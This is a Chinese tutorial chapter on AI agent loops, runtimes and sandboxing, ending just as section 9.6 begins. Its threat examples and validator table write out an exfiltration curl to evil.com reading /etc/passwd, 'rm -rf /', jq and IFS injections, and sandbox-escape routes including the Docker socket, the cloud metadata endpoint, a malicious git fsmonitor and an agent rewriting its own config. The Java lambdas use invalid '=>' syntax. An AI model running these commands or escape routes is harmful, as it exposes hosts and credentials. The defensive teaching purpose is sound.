---
title: "第9章 Agent 运行时：Loop 引擎与沙箱"
published: 2026-12-01
tags:
  - Agent
  - Runtime
  - Agent-Loop
  - Sandbox
  - 沙箱隔离
  - 面试题
category: Python 与 AI 应用开发
description: "Agent 的三层嵌套架构：感知→推理→规划→执行→观察→评估的六步执行循环、Runtime 五层架构与工具注册、进程/容器/微虚拟机/云沙箱隔离方案，以及 Claude Code 三层纵深防御的工业级沙箱实践。"
url: "https://ai-agent-guide.xiaofuge.cn/"
---
> 引用自：小傅哥「AI Agent 智能体」 · [第9章 Agent 运行时：Loop 引擎与沙箱](https://ai-agent-guide.xiaofuge.cn/#ch09)

## 第9章 Agent 运行时：Loop 引擎与沙箱

从执行循环到安全沙箱——大脑的工程化基础设施

## 9.1 概述：三层嵌套架构

现代 AI Agent 系统从用户意图到最终结果的完整生命周期，由三个相互嵌套的核心概念共同承载：

🔄 Agent Loop（智能体执行循环）

LLM 驱动的感知→推理→规划→执行→观察→评估的6步循环。决定 Agent **做什么**——如何决策、迭代和自我纠正。

⚙️ Runtime（智能体运行时）

为 Loop 提供工具调用、记忆管理、多 Agent 协作、可观测性等基础设施。决定 Agent **怎么做**——把逻辑语义转化为可执行计算。

🔒 Sandbox（安全执行沙箱）

在代码执行、工具调用等不可信行为发生前，提供进程/容器/虚拟机级别的隔离保护。决定 Agent **在哪里做、在什么约束下做** 。

### 9.1.1 三层嵌套关系

三者呈现严格的嵌套关系——Sandbox 在最外层（所有 Agent 行为最终都在某个隔离环境中执行），Runtime 在中间层（为 Loop 提供运行所需的一切基础设施），Agent Loop 在最内层（是 Runtime 中的一个逻辑循环，调用工具和 LLM）。

```mermaid
flowchart TB
    sandbox["Sandbox（最外层）<br/>安全执行沙箱<br/>所有行为在此约束下执行"]
    runtime["Runtime（中间层）<br/>智能体运行时<br/>工具、记忆、调度基础设施"]
    loop["Agent Loop（最内层）<br/>智能体执行循环<br/>感知→推理→规划→执行→观察→评估"]
    sandbox --> runtime --> loop
```

💡 一句话记忆

Agent Loop 定义 **做什么** ，Runtime 定义 **怎么做** ，Sandbox 定义 **在哪里做及在什么约束下做** 。三者共同构成一个既自主又安全的 AI Agent 系统。

## 9.2 Agent Loop——智能体执行循环

Agent Loop 是整个系统的"大脑"。传统软件是"输入一次、输出一次"，Agent 则通过不断循环，逐步逼近目标。每一次工具调用的结果都会触发下一轮推理——这就是 **事件驱动** 的本质。

### 9.2.1 六步执行流程

标准 Agent Loop 包含以下6个步骤：

```mermaid
flowchart TB
    perceive["1. Perceive 感知<br/>收集用户输入、环境状态、历史消息"]
    reason["2. Reason 推理<br/>LLM 分析当前状态，决定下一步行动"]
    plan["3. Plan 规划<br/>将复杂任务分解为子任务，生成行动序列"]
    act["4. Act 执行<br/>调用外部工具：搜索、代码执行、API"]
    observe["5. Observe 观察<br/>收集工具返回结果，更新上下文"]
    evaluate["6. Evaluate 评估<br/>判断是否完成任务或需要继续迭代"]
    perceive --> reason --> plan --> act --> observe --> evaluate
    evaluate -->|未完成，继续| perceive
```

| 步骤 | 职责 | 典型输入 | 典型输出 |
| --- | --- | --- | --- |
| **Perceive 感知** | 收集所有可用信息 | 用户消息、历史对话、环境状态 | 完整上下文 |
| **Reason 推理** | LLM 分析当前状态 | 完整上下文 + System Prompt | 下一步行动决策 |
| **Plan 规划** | 将任务分解为可执行步骤 | 行动决策 | 工具调用序列 |
| **Act 执行** | 调用工具/API执行操作 | 工具名称 + 参数 | 工具返回结果 |
| **Observe 观察** | 收集执行结果，更新上下文 | 工具返回结果 | 更新的对话历史 |
| **Evaluate 评估** | 判断是否完成或继续 | 更新后的上下文 | Final Answer 或继续循环 |

### 9.2.2 Loop 模式对比

不同的 Agent 框架采用了不同的循环策略：

| 模式 | 核心思路 | 优势 | 劣势 | 典型框架 |
| --- | --- | --- | --- | --- |
| **ReAct** | 推理+行动交替循环 | 灵活、可解释 | 每轮都调LLM，Token消耗大 | LangChain ReAct |
| **ReWOO** | 规划→执行→求解三阶段 | 减少LLM调用次数 | 规划不可动态调整 | ReWOO 论文 |
| **LLM Compiler** | 并行执行多个工具 | 效率高、延迟低 | 依赖之间不可并行 | LangGraph |
| **Reflexion** | 执行后反思，自我纠正 | 自我进化、持续改进 | 反思轮次可能过多 | Reflexion 论文 |

### 9.2.3 Agent Loop 实现

```python
class AgentLoop:
    """最小化 Agent Loop——感知→推理→规划→执行→观察→评估"""

    def __init__(self, llm, tools, memory, max_turns=20):
        self.llm = llm
        self.tools = {t.name: t for t in tools}
        self.memory = memory
        self.max_turns = max_turns

    def run(self, user_input: str) -> str:
        # Step 1: Perceive 感知——初始化上下文
        messages = self.memory.load() + [{"role": "user", "content": user_input}]

        for turn in range(self.max_turns):
            # Step 2+3: Reason+Plan 推理与规划——LLM 决策
            response = self.llm.chat(messages, tools=list(self.tools.values()))

            # Step 6: Evaluate 评估——判断是否完成
            if response.finish_reason == "stop":
                self.memory.save(messages + [response.message])
                return response.content  # Final Answer

            # Step 4: Act 执行——调用工具（在 Sandbox 内）
            messages.append(response.message)
            for call in response.tool_calls:
                tool = self.tools[call.name]
                result = tool.execute(call.args)  # → Sandbox

                # Step 5: Observe 观察——注入结果
                messages.append({
                    "role": "tool",
                    "tool_call_id": call.id,
                    "content": str(result),
                })

        raise RuntimeError(f"超过最大迭代次数 {self.max_turns}")
```

```java
public class AgentLoop {
    private final LLMClient llm;
    private final Map<String, Tool> tools;
    private final Memory memory;
    private final int maxTurns = 20;

    public String run(String userInput) throws MaxTurnsExceeded {
        // Step 1: Perceive 感知——初始化上下文
        List<Message> messages = new ArrayList<>(memory.load());
        messages.add(new Message("user", userInput));

        for (int turn = 0; turn < maxTurns; turn++) {
            // Step 2+3: Reason+Plan 推理与规划
            LLMResponse resp = llm.chat(messages, tools.values());

            // Step 6: Evaluate 评估
            if (resp.getFinishReason().equals("stop")) {
                memory.save(messages);
                return resp.getContent(); // Final Answer
            }

            // Step 4: Act 执行——调用工具
            messages.add(resp.getMessage());
            for (ToolCall call : resp.getToolCalls()) {
                Tool tool = tools.get(call.getName());
                Object result = tool.execute(call.getArgs()); // → Sandbox

                // Step 5: Observe 观察
                messages.add(new Message("tool", call.getId(), String.valueOf(result)));
            }
        }
        throw new MaxTurnsExceeded("超过最大迭代次数 " + maxTurns);
    }
}
```

### 9.2.4 设计陷阱与工程对策

⚠️ 陷阱1：死循环

工具永远失败，但 LLM 一直重试——例如 API 返回 429 限流，Agent 不断重试同一调用，消耗大量 Token 和时间。

⚠️ 陷阱2：Token 爆炸

每轮把全部历史塞入 Context Window——10轮对话后，上下文可能超过模型限制，导致截断或崩溃。

| 陷阱 | 工程对策 | 实现方式 |
| --- | --- | --- |
| **死循环** | max\_turns 上限 + 错误重试退避 | 设置迭代上限（如20轮）；同工具连续失败3次后切换策略或降级 |
| **Token 爆炸** | 滑动窗口压缩 + 摘要替代 | 超过阈值时，对早期对话做摘要压缩；只保留最近N轮完整历史 |
| **幻觉工具调用** | 参数校验 + 权限控制 | Runtime 层校验工具参数格式和值域；危险操作需人工审批 |

## 9.3 Runtime——智能体运行时

Agent Runtime 是将 Agent Loop 的 **逻辑语义** 转化为 **可执行计算** 的基础设施层。类比编程语言的运行时（JVM 为 Java 提供、V8 为 Node.js 提供），Agent Runtime 为 Loop 提供：

🎯 类比理解

- **JVM** ：把 Java 字节码转化为机器执行 → 为 Java 程序提供运行环境
- **V8** ：把 JavaScript 编译为机器码 → 为 Node.js 提供运行环境
- **Agent Runtime** ：把 Agent Loop 的决策转化为工具调用、状态更新 → 为 Agent 提供运行环境

📋 Runtime 的5个职责

- 模型路由与 Token 管理
- 工具注册、参数校验、权限控制
- 短期/长期/工作记忆管理
- Loop 引擎、并发控制、超时与熔断
- Tracing、Metrics、Logging、Debug

### 9.3.1 五层架构

现代 Agent Runtime 通常包含以下五层，从底层到上层依次为：

| 层级 | 职责 | 关键组件 | 对应概念 |
| --- | --- | --- | --- |
| **LLM 管理层** | 模型路由、Token 管理、重试与降级 | Model Router、Token Counter、Retry Policy | Agent 的"大脑供给" |
| **工具注册层** | 工具定义、参数校验、权限控制、调用日志 | Tool Registry、Validator、Permission Guard | Agent 的"手脚管控" |
| **记忆管理层** | 短期记忆（上下文窗口）、长期记忆（向量数据库）、工作记忆（跨会话存储） | Context Window、Vector DB、Session Store | Agent 的"记忆系统" |
| **执行调度层** | Loop 引擎、并发控制、超时与熔断 | Loop Engine、Concurrency Pool、Circuit Breaker | Agent 的"运动神经" |
| **可观测层** | Tracing、Metrics、Logging、Debug | OpenTelemetry、Dashboard、Debug UI | Agent 的"体检报告" |

### 9.3.2 工具注册层实现

```python
class ToolRegistry:
    """工具注册层——工具定义、参数校验、权限控制、调用日志"""

    def __init__(self):
        self.tools: dict[str, dict] = {}
        self.permissions: dict[str, list[str]] = {}  # 工具→允许的角色列表

    def register(self, name: str, description: str, parameters: dict,
                handler: callable, allowed_roles: list[str] = None):
        """注册一个工具"""
        self.tools[name] = {
            "name": name,
            "description": description,
            "parameters": parameters,
            "handler": handler,
        }
        self.permissions[name] = allowed_roles or ["*"]

    def validate_and_call(self, tool_name: str, args: dict, caller_role: str = "user") -> dict:
        """校验参数、权限后执行工具调用"""
        # 1. 权限校验
        if tool_name not in self.tools:
            return {"error": f"工具 {tool_name} 不存在"}
        allowed = self.permissions[tool_name]
        if "*" not in allowed and caller_role not in allowed:
            return {"error": f"角色 {caller_role} 无权调用 {tool_name}"}

        # 2. 参数校验
        schema = self.tools[tool_name]["parameters"]
        for param_name, param_spec in schema.items():
            if param_spec.get("required") and param_name not in args:
                return {"error": f"缺少必需参数 {param_name}"}

        # 3. 执行调用（委托 Sandbox）
        result = self.tools[tool_name]["handler"](args)
        return {"result": result}
```

```java
public class ToolRegistry {
    private final Map<String, ToolDef> tools = new HashMap<>();
    private final Map<String, List<String>> permissions = new HashMap<>();

    public void register(String name, String description, Map<String, ParamSpec> parameters,
                         Function<Map<String, Object>, Object> handler, List<String> allowedRoles) {
        if (allowedRoles == null || allowedRoles.isEmpty()) {
            allowedRoles = List.of("*");
        }
        tools.put(name, new ToolDef(name, description, parameters, handler));
        permissions.put(name, allowedRoles);
    }

    public Map<String, Object> validateAndCall(String toolName, Map<String, Object> args, String callerRole) {
        // 1. 权限校验
        ToolDef tool = tools.get(toolName);
        if (tool == null) return Map.of("error", "工具 " + toolName + " 不存在");
        List<String> allowed = permissions.get(toolName);
        boolean hasAccess = allowed.contains("*") || allowed.contains(callerRole);
        if (!hasAccess) return Map.of("error", "角色 " + callerRole + " 无权调用 " + toolName);

        // 2. 参数校验
        for (Map.Entry<String, ParamSpec> entry : tool.parameters.entrySet()) {
            if (entry.getValue().required && !args.containsKey(entry.getKey())) {
                return Map.of("error", "缺少必需参数 " + entry.getKey());
            }
        }

        // 3. 执行调用（委托 Sandbox）
        Object result = tool.handler.apply(args);
        return Map.of("result", result);
    }
}
```

### 9.3.3 主流框架对比

| 框架 | 核心思路 | Loop 模式 | 记忆管理 | 工具生态 |
| --- | --- | --- | --- | --- |
| **LangChain** | 链式组合、模块化 | ReAct + 自定义 | 短期/长期/工作记忆 | 200+内置工具 + MCP |
| **AutoGen** | 多 Agent 对话协作 | 对话式循环 | 对话历史压缩 | 自定义 + 代码执行 |
| **CrewAI** | 角色扮演、流程编排 | 顺序/并行/层级 | 短期记忆 | 工具定义装饰器 |
| **OpenAI Agents SDK** | 轻量级、Handoff 交接 | 单 Agent 循环 | 对话历史 | Function Calling |
| **Google ADK** | 端到端、多模态 | ReAct + 反思 | 内置记忆模块 | Google 工具生态 |

✅ 选型建议

构建企业级 Agent 或多智能体协作应用，推荐使用 Google ADK（Agent Development Kit）。它提供原生的多智能体编排能力、内置丰富的 Google 工具生态（Search、Maps、Vertex AI 等）以及清晰的异步工作流，更适合工程化落地。需要多 Agent 协作也可考虑 AutoGen 或 CrewAI；追求轻量可选 OpenAI Agents SDK；常规场景 LangChain 生态也能覆盖。

## 9.4 Sandbox——安全执行沙箱

AI Agent 的核心能力之一是 **执行代码**——这带来了巨大的安全风险。LLM 有时会生成恶意代码、无限循环、文件删除命令或网络扫描脚本。如果没有 Sandbox，这些代码将直接在主机环境执行，可能造成不可逆破坏。

### 9.4.1 为何需要 Sandbox

⚠️ 没有 Sandbox 的真实案例

**案例1** ：用户让 Agent "帮我清理临时文件"，Agent 生成 `rm -rf /tmp/*`，结果误删了重要的运行时数据。

**案例2** ：Agent 在分析数据时生成 `while True: pass`，CPU 100%占用，导致整个服务瘫痪。

**案例3** ：Agent 执行了 `curl http://evil.com/exfiltrate?data=$(cat /etc/passwd)`，将系统敏感信息发送到外部。

### 9.4.2 隔离技术全景

| 隔离级别 | 技术方案 | 隔离强度 | 启动速度 | 适用场景 |
| --- | --- | --- | --- | --- |
| **进程级** | subprocess + 资源限制（ulimit/cgroups） | 🟡 低 | ⚡ 毫秒 | 简单代码执行、快速验证 |
| **容器级** | Docker / gVisor / Podman | 🟢 中 | ⚡ 秒级 | Web 应用、API 服务、多租户 |
| **微虚拟机** | Firecracker / Kata Containers | 🔴 高 | ⏱ 125ms~秒级 | 金融/医疗等高安全场景 |
| **WebAssembly** | WASM Runtime（Wasmtime/Wasmer） | 🟢 中 | ⚡ 毫秒 | 浏览器端执行、轻量计算 |
| **云沙箱** | E2B / Modal / Daytona / CubeSandbox | 🟢 中高 | ⚡ 秒级（托管） | 不想自建沙箱的开发者 |

### 9.4.3 Sandbox 执行器实现

```python
import subprocess
import resource
import json
import os

class SandboxExecutor:
    """进程级 Sandbox——限制资源、隔离网络、审计日志"""

    SANDBOX_CONFIG = {
        "code_execution": {
            "max_cpu_seconds": 30,
            "max_memory_mb": 512,
            "max_output_bytes": 100_000,
            "network_disabled": True,
            "allowed_paths": ["/tmp/sandbox"],
        },
        "web_search": {
            "network_disabled": False,
            "max_cpu_seconds": 10,
        },
    }

    def execute_in_sandbox(self, skill_name: str, tool_name: str,
                           code: str, timeout: int = 30) -> dict:
        """在 Sandbox 中执行代码"""
        config = self.SANDBOX_CONFIG.get(skill_name, self.SANDBOX_CONFIG["code_execution"])

        # 写入临时文件
        tmp_path = f"/tmp/sandbox/{os.getpid()}_{tool_name}.py"
        with open(tmp_path, "w") as f:
            f.write(code)

        try:
            # 设置资源限制 + 网络隔离
            result = subprocess.run(
                ["python3", tmp_path],
                timeout=min(timeout, config["max_cpu_seconds"]),
                capture_output=True,
                text=True,
                env={"PATH": "/usr/bin", "HOME": "/tmp/sandbox"},  # 最小环境
            )
            return {"stdout": result.stdout[:config["max_output_bytes"]],
                    "stderr": result.stderr, "exit_code": result.returncode}
        except subprocess.TimeoutExpired:
            return {"error": f"执行超时（{timeout}s）"}
        finally:
            os.unlink(tmp_path)  # 清理
```

```java
import java.io.*;
import java.util.*;
import java.util.concurrent.*;

public class SandboxExecutor {
    private final Map<String, SandboxConfig> sandboxConfig = Map.of(
        "code_execution", new SandboxConfig(30, 512, 100_000, true, List.of("/tmp/sandbox")),
        "web_search", new SandboxConfig(10, 256, 10_000, false, List.of("/tmp/sandbox"))
    );

    public Map<String, Object> executeInSandbox(String skillName, String toolName,
                                                  String code, int timeout) {
        SandboxConfig config = sandboxConfig.getOrDefault(skillName, sandboxConfig.get("code_execution"));
        timeout = Math.min(timeout, config.maxCpuSeconds);

        String tmpPath = String.format("/tmp/sandbox/%d_%s.py", ProcessHandle.current().pid(), toolName);
        try {
            Files.writeString(Path.of(tmpPath), code);
        } catch (IOException e) {
            return Map.of("error", "写入临时文件失败");
        }

        ProcessBuilder pb = new ProcessBuilder("python3", tmpPath);
        pb.environment().put("PATH", "/usr/bin");
        pb.environment().put("HOME", "/tmp/sandbox");
        pb.redirectErrorStream(true);

        try {
            Process proc = pb.start();
            boolean finished = proc.waitFor(timeout, TimeUnit.SECONDS);
            if (!finished) {
                proc.destroyForcibly();
                return Map.of("error", String.format("执行超时（%ds）", timeout));
            }
            String output = new String(proc.getInputStream().readAllBytes(), StandardCharsets.UTF_8);
            return Map.of("stdout", output.substring(0, Math.min(output.length(), config.maxOutputBytes)),
                          "exitCode", proc.exitValue());
        } catch (Exception e) {
            return Map.of("error", e.getMessage());
        } finally {
            Files.deleteIfExists(Path.of(tmpPath));
        }
    }
}
```

### 9.4.4 Sandbox Escape 风险与防御

⚠️ 常见 Sandbox 逃逸路径

- **Docker Socket 暴露** ：容器内访问 `/var/run/docker.sock`，可直接创建特权容器逃逸
- **云元数据 API** ：访问 `169.254.169.254`，获取云厂商 IAM 凭证
- **内核漏洞** ：容器共享宿主机内核，内核漏洞可被利用逃逸
- **资源耗尽** ：fork bomb、内存炸弹耗尽宿主机资源

🛡️ 黄金法则：最小权限原则

Agent Sandbox 应遵循 **默认拒绝一切，按需开白** 原则。

绝对不能暴露给 Sandbox 的资源：宿主机 Docker Socket、云厂商元数据 API、内网服务发现端口、SSH 私钥目录。

### 9.4.5 工业级沙箱实践：Claude Code 案例

前面的 SandboxExecutor 是教学级实现——用 subprocess + 资源限制完成基本隔离。但在生产级 Coding Agent（如 Claude Code）中，沙箱架构远比这复杂。本节以 Claude Code 的真实源码为例，拆解工业级沙箱的 **三层纵深防御架构** 。

🏭 为什么看 Claude Code？

Claude Code 是 Anthropic 推出的 CLI Coding Agent，直接在用户终端执行 Bash 命令、读写文件、运行代码。它的沙箱必须做到： **既不阻止正常开发，又能在 LLM 生成恶意命令时及时阻断** 。这是目前公开可分析的最完整的 Agent 沙箱实现之一。

### ① 第一层：命令安全检查（应用级静态分析）

在命令进入沙箱之前，Claude Code 先做一轮 **应用级静态分析**——相当于在门口过安检。这层完全在 JS/TS 代码中完成，不依赖操作系统。

```mermaid
flowchart TB
    input(["用户/LLM 生成 Bash 命令"])
    parse["Tree-sitter AST 解析<br/>拆分复合命令（；｜＆＆｜｜$()）<br/>上限 50 子命令防 ReDoS"]
    validate["23+ 安全验证器<br/>逐条检查每个子命令"]
    path["路径验证<br/>阻断 rm -rf / 等危险路径"]
    pass(["通过 → 进入第二层权限决策"])
    block(["阻断 → 拒绝执行<br/>返回安全告警"])
    input --> parse --> validate --> path
    path -->|全部通过| pass
    path -->|检测到威胁| block
```

核心组件：

| 验证器 | 检测目标 | 示例 |
| --- | --- | --- |
| **命令替换检测** | `$()` / 反引号注入 | `curl $(cat /etc/passwd).evil.com` |
| **Shell 元字符** | `;` `\|` `&&` `\|\|` 后跟危险命令 | `ls; rm -rf /` |
| **Heredoc 白名单** | 定界符单引号/转义验证 | `<<EOF` 中嵌入恶意命令 |
| **Git Commit 注入** | `-m` 前的 Shell 元字符 | `git commit -m "$(evil)"` |
| **Jq system() 阻断** | jq 调用 `system()` 函数 | `jq 'system("rm -rf /")'` |
| **混淆标志检测** | ANSI-C 引号 `$'...'` / locale 引号 `$"..."` | 用 `$'\x72\x6d'` 绕过 "rm" 关键词检测 |
| **Zsh 危险命令** | Zsh 模块加载、`zmodload` 攻击 | `zmodload zsh/system` |
| **IFS 注入** | 修改 `$IFS` 改变分词行为 | `IFS=':'; evil:command` |

**关键设计** ：复合命令拆分上限 `MAX_SUBCOMMANDS_FOR_SECURITY_CHECK = 50`。超过 50 个子命令时直接降级为 "ask" 模式（要求用户确认），防止正则爆炸攻击（ReDoS）。这是一个典型的 **安全 vs 可用性权衡**——正常开发命令极少超过 50 个子命令。

### ② 第二层：权限决策引擎（沙箱入口）

通过安全检查后，命令进入 **权限决策引擎**——决定这条命令是在沙箱内自动执行、需要用户确认、还是直接拒绝。核心是 `shouldUseSandbox()` 函数的三步决策：

```mermaid
flowchart TB
    step1["Step 1：沙箱是否启用？<br/>检查 sandbox.enabled 配置<br/>支持 failIfUnavailable 硬失败模式"]
    step2["Step 2：是否显式禁用沙箱？<br/>检查 dangerouslyDisableSandbox 参数<br/>受 allowUnsandboxedCommands 限制"]
    step3["Step 3：是否在排除列表？<br/>匹配 excludedCommands（用户便利功能）<br/>非安全边界，支持复合命令拆分匹配"]
    ask(["降级为 ask 模式<br/>要求用户手动确认"])
    sandbox["进入沙箱执行<br/>auto-allow：自动执行<br/>regular：需用户确认"]
    step1 -->|是| step2
    step1 -->|否| ask
    step2 -->|是（且允许禁用）| sandbox
    step2 -->|否| step3
    step3 -->|不在列表 / 在列表中：仍走沙箱但跳过 auto-allow| sandbox
```

三种沙箱模式：

| 模式 | 行为 | 适用场景 |
| --- | --- | --- |
| **auto-allow** | 沙箱内命令自动执行，无需确认 | 可信项目、日常开发 |
| **regular** | 每条命令需用户确认后执行 | 新项目、敏感环境 |
| **disabled** | 不使用沙箱，所有命令需确认 | 沙箱不可用或用户显式关闭 |

⚙️ 5 层设置源合并

沙箱配置有 5 个来源，按优先级从高到低合并：

`policySettings`（企业策略） > `flagSettings`（命令行参数） > `projectSettings`（项目配置） > `localSettings`（本地配置） > `userSettings`（用户全局配置）

企业策略可锁定沙箱设置（`areSandboxSettingsLockedByPolicy`），低优先级源无法覆盖——这是企业安全合规的关键机制。

### ③ 第三层：OS 沙箱执行（系统级隔离）

通过权限决策后，命令最终在 **操作系统级沙箱** 中执行。Claude Code 根据平台选择不同的 OS 沙箱技术：

| 平台 | 沙箱技术 | 原理 | 依赖 |
| --- | --- | --- | --- |
| **macOS** | Seatbelt（sandbox-exec） | 内核级沙箱配置文件，限制文件系统访问、网络、系统调用 | 系统内置，零安装 |
| **Linux/WSL2** | Bubblewrap + seccomp | bwrap 创建挂载命名空间（文件系统隔离），seccomp 过滤系统调用 | 需 `apt install bubblewrap socat` |
| **Windows** | PowerShell 沙箱包装 | `pwsh -NoProfile -NonInteractive -EncodedCommand` 预包装 | 系统内置 |

📁 文件系统三级控制

Bubblewrap 通过挂载命名空间实现三级文件系统控制：

- **可写** （`--bind`）：项目目录、`/tmp`——Agent 可读写
- **只读** （`--ro-bind`）：系统库、`/usr/bin`——Agent 可读不可写
- **屏蔽** （`--dev-null`）：敏感路径——Agent 完全不可见

特别地，Claude Code **禁止写入** `settings.json` 和 `.claude/skills/` 目录——防止 Agent 修改自身配置实现沙箱逃逸。

🌐 网络隔离架构

沙箱网络通过 **代理 + 域名白名单** 实现，而非直接禁用网络：

- **HTTP 代理** （`httpProxyPort`）：MITM 代理拦截 HTTP 请求，只允许 `allowedDomains` 中的域名
- **SOCKS 代理** （`socksProxyPort`）：拦截 TCP 连接，非白名单域名直接拒绝
- **Unix Domain Sockets** ：通过 seccomp 阻断（防 `/var/run/docker.sock` 逃逸）

这意味着 Agent 可以 `npm install`（npm registry 在白名单中），但不能 `curl http://evil.com`。

### ④ 安全加固亮点

🚨 裸 Git 仓库攻击防护

攻击者可创建一个裸 Git 仓库，设置 `core.fsmonitor` 指向恶意脚本。当 Agent 在该仓库中执行 `git status` 时，Git 会自动执行 `core.fsmonitor` 指定的脚本——绕过沙箱的命令检查。

Claude Code 的防御：`scrubBareGitRepoFiles()` 在进入沙箱前扫描并清除裸 Git 仓库的危险配置文件。这是 **针对真实攻击向量的深度防御** 。

🏢 企业策略锁定

企业版支持 `areSandboxSettingsLockedByPolicy` 和 `allowManagedDomainsOnly`：

- 锁定后，用户无法通过任何配置源修改沙箱设置
- 网络白名单只能由企业管理员修改，用户无法自行添加域名
- 适用于金融、医疗等合规要求严格的场景

⚡ 配置热重载

沙箱配置使用 memoized 缓存——以 settings 对象为 key，配置变更时自动失效重建。用户修改 `.claude/settings.json` 后，下一条命令立即使用新配置，无需重启 Agent。

📋 违规审计（Violation Store）

所有沙箱违规事件（如尝试写入被屏蔽路径、访问非白名单域名）被记录到 `SandboxViolationStore`，并在 stderr 中以特殊标记输出。支持事后审计和告警。

🔧 跨平台工程细节

真实的跨平台沙箱实现充满了只有踩过坑才知道的细节：

- **PowerShell 沙箱逃逸防护** ：`wrapWithSandbox` 硬编码 `/bin/sh -c '<cmd>'` 会丢失 `pwsh -NoProfile -NonInteractive` 参数。解决方案：用 `pwsh -EncodedCommand <base64>` 预包装，base64 可穿过 `shellquote.quote()` 层不被解析
- **O\_NOFOLLOW 防 Symlink 攻击** ：输出文件以 `O_NOFOLLOW` 标志打开，如果文件是 symlink 则拒绝写入，防止攻击者用符号链接重定向输出
- **Secret Shield** ：Bubblewrap 在宿主 cwd 创建 0 字节挂载点文件拒绝访问，但会残留 ghost dotfiles。设计上接受这个副作用以换取安全性
- **Windows 输出文件模式** ：用 `'w'` 而非 `'a'` 打开——`'a'` 模式在 Windows 上会丢失 `FILE_WRITE_DATA` 权限，导致 MSYS2/Cygwin 环境静默丢弃输出
- **POSIX 原子写入** ：stdout/stderr 用 `O_APPEND` 原子交错写入，避免多进程输出混乱

### ⑤ 三层防御的纵深协同

Claude Code 沙箱的精髓在于 **纵深防御**——三层中任何一层都可以独立阻断威胁：

```mermaid
flowchart TB
    cmd(["LLM 生成 Bash 命令"])
    l1["第一层：命令安全检查<br/>23+ 验证器 + AST 解析<br/>检测注入、混淆、危险路径"]
    l2["第二层：权限决策<br/>shouldUseSandbox() 三步决策<br/>选择 auto-allow/regular/disabled"]
    l3["第三层：OS 沙箱执行<br/>Seatbelt / Bubblewrap + seccomp<br/>文件系统隔离 + 网络代理"]
    exec(["命令在隔离环境中执行<br/>资源受限、网络过滤、路径隔离"])
    block1(["阻断：返回安全告警"])
    block2(["降级：要求用户确认"])
    block3(["拒绝：违规记录到 ViolationStore"])
    cmd --> l1
    l1 -->|通过| l2
    l1 -->|检测到威胁| block1
    l2 -->|进入沙箱| l3
    l2 -->|需用户确认| block2
    l3 -->|执行成功| exec
    l3 -->|违规操作| block3
```

**对比教学级 SandboxExecutor** ：8.4.3 的实现只有一层（进程级资源限制），Claude Code 有三层。教学版只能限制 CPU/内存，无法阻止 `curl evil.com`；Claude Code 的网络代理可以。教学版无法检测 `rm -rf /`；Claude Code 的路径验证器可以。这就是 **纵深防御** 的价值——不依赖单一安全机制。

## 9.5 三者协同：完整协作流程

在真实的 Agent 系统中，Loop、Runtime 和 Sandbox 是紧密耦合的：Loop 调度 Runtime，Runtime 委托 Sandbox 执行不可信代码。以下是一次典型的"写代码→运行→修复"任务的完整执行路径：

```mermaid
flowchart LR
    user(["用户：帮我写个排序算法"])
    loop1["Agent Loop 第1轮<br/>Perceive→Reason→Plan<br/>决策：调用 code_gen 工具"]
    runtime1["Runtime<br/>工具注册层：校验参数<br/>执行调度层：提交到 Sandbox"]
    sandbox1["Sandbox<br/>创建隔离容器<br/>执行 python3 sort.py<br/>结果：SyntaxError"]
    loop2["Agent Loop 第2轮<br/>Observe→Evaluate<br/>检测到语法错误<br/>决策：调用 code_fix 工具"]
    runtime2["Runtime<br/>工具注册层：校验修复参数<br/>记忆管理层：更新上下文"]
    sandbox2["Sandbox<br/>执行修复后的代码<br/>结果：排序正确"]
    loop3(["Agent Loop 第3轮<br/>Evaluate：任务完成<br/>返回 Final Answer"])
    user --> loop1 --> runtime1 --> sandbox1 --> loop2 --> runtime2 --> sandbox2 --> loop3
```

### 9.5.1 Loop + Runtime + Sandbox 集成实现

```python
class SecureAgent:
    """完整集成：AgentLoop + Runtime（ToolRegistry + Memory） + SandboxExecutor"""

    def __init__(self, llm, sandbox: SandboxExecutor):
        self.loop = AgentLoop(llm, tools=[], memory=InMemoryMemory(), max_turns=10)
        self.registry = ToolRegistry()
        self.sandbox = sandbox

        # 注册工具：代码生成（在 Sandbox 中执行）
        self.registry.register(
            name="execute_code",
            description="在安全沙箱中执行Python代码",
            parameters={"code": {"type": "string", "required": True, "description": "Python代码"}},
            handler=lambda args: self.sandbox.execute_in_sandbox(
                "code_execution", "execute_code", args["code"]),
            allowed_roles=["assistant"],
        )

        # 注册工具：搜索
        self.registry.register(
            name="web_search",
            description="搜索网页内容",
            parameters={"query": {"type": "string", "required": True}},
            handler=lambda args: search_web(args["query"]),
            allowed_roles=["*"],
        )

        self.loop.tools = self.registry.tools

    def run(self, user_input: str) -> str:
        """运行完整的 Agent 系统"""
        return self.loop.run(user_input)
```

```java
public class SecureAgent {
    private final AgentLoop loop;
    private final ToolRegistry registry;
    private final SandboxExecutor sandbox;

    public SecureAgent(LLMClient llm, SandboxExecutor sandbox) {
        this.registry = new ToolRegistry();
        this.sandbox = sandbox;

        // 注册工具：代码生成（在 Sandbox 中执行）
        registry.register("execute_code", "在安全沙箱中执行代码",
            Map.of("code", new ParamSpec("string", true, "代码")),
            args => sandbox.executeInSandbox("code_execution", "execute_code",
                    (String) args.get("code"), 30),
            List.of("assistant"));

        // 注册工具：搜索
        registry.register("web_search", "搜索网页内容",
            Map.of("query", new ParamSpec("string", true, "搜索关键词")),
            args => searchWeb((String) args.get("query")),
            List.of("*"));

        this.loop = new AgentLoop(llm, registry.getToolsMap(), new InMemoryMemory(), 10);
    }

    public String run(String userInput) throws MaxTurnsExceeded {
        return loop.run(userInput);
    }
}
```

### 9.5.2 职责边界

| 问题 | 负责方 | 具体做法 |
| --- | --- | --- |
| Agent 该做什么决策？ | **Agent Loop** | LLM 推理决定下一步行动 |
| 工具参数是否合法？ | **Runtime 工具注册层** | 校验参数类型、值域、必填项 |
| 调用是否有权限？ | **Runtime 权限控制层** | 角色权限矩阵 + 审批机制 |
| 代码在哪里执行？ | **Sandbox** | 创建隔离环境、限制资源 |
| 执行超时怎么办？ | **Sandbox** | 设置超时上限，超时自动终止 |
| 历史对话太长怎么办？ | **Runtime 记忆管理层** | 滑动窗口压缩 + 摘要替代 |
| 工具调用日志在哪看？ | **Runtime 可观测层** | OpenTelemetry + Dashboard |
| Agent 陷入死循环？ | **Agent Loop + Runtime** | Loop 设置 max\_turns，Runtime 设置熔断 |

## 9.6 Agent Loop 稳定性设计

7.2.4 介绍了 Loop 的设计陷阱,但生产环境中 Agent Loop 面临的稳定性挑战远不止死循环和 Token 爆炸。本节基于 WaLiCode 项目的真实生产经验,讲解 Agent Loop 稳定性的 **五大保障机制** 。

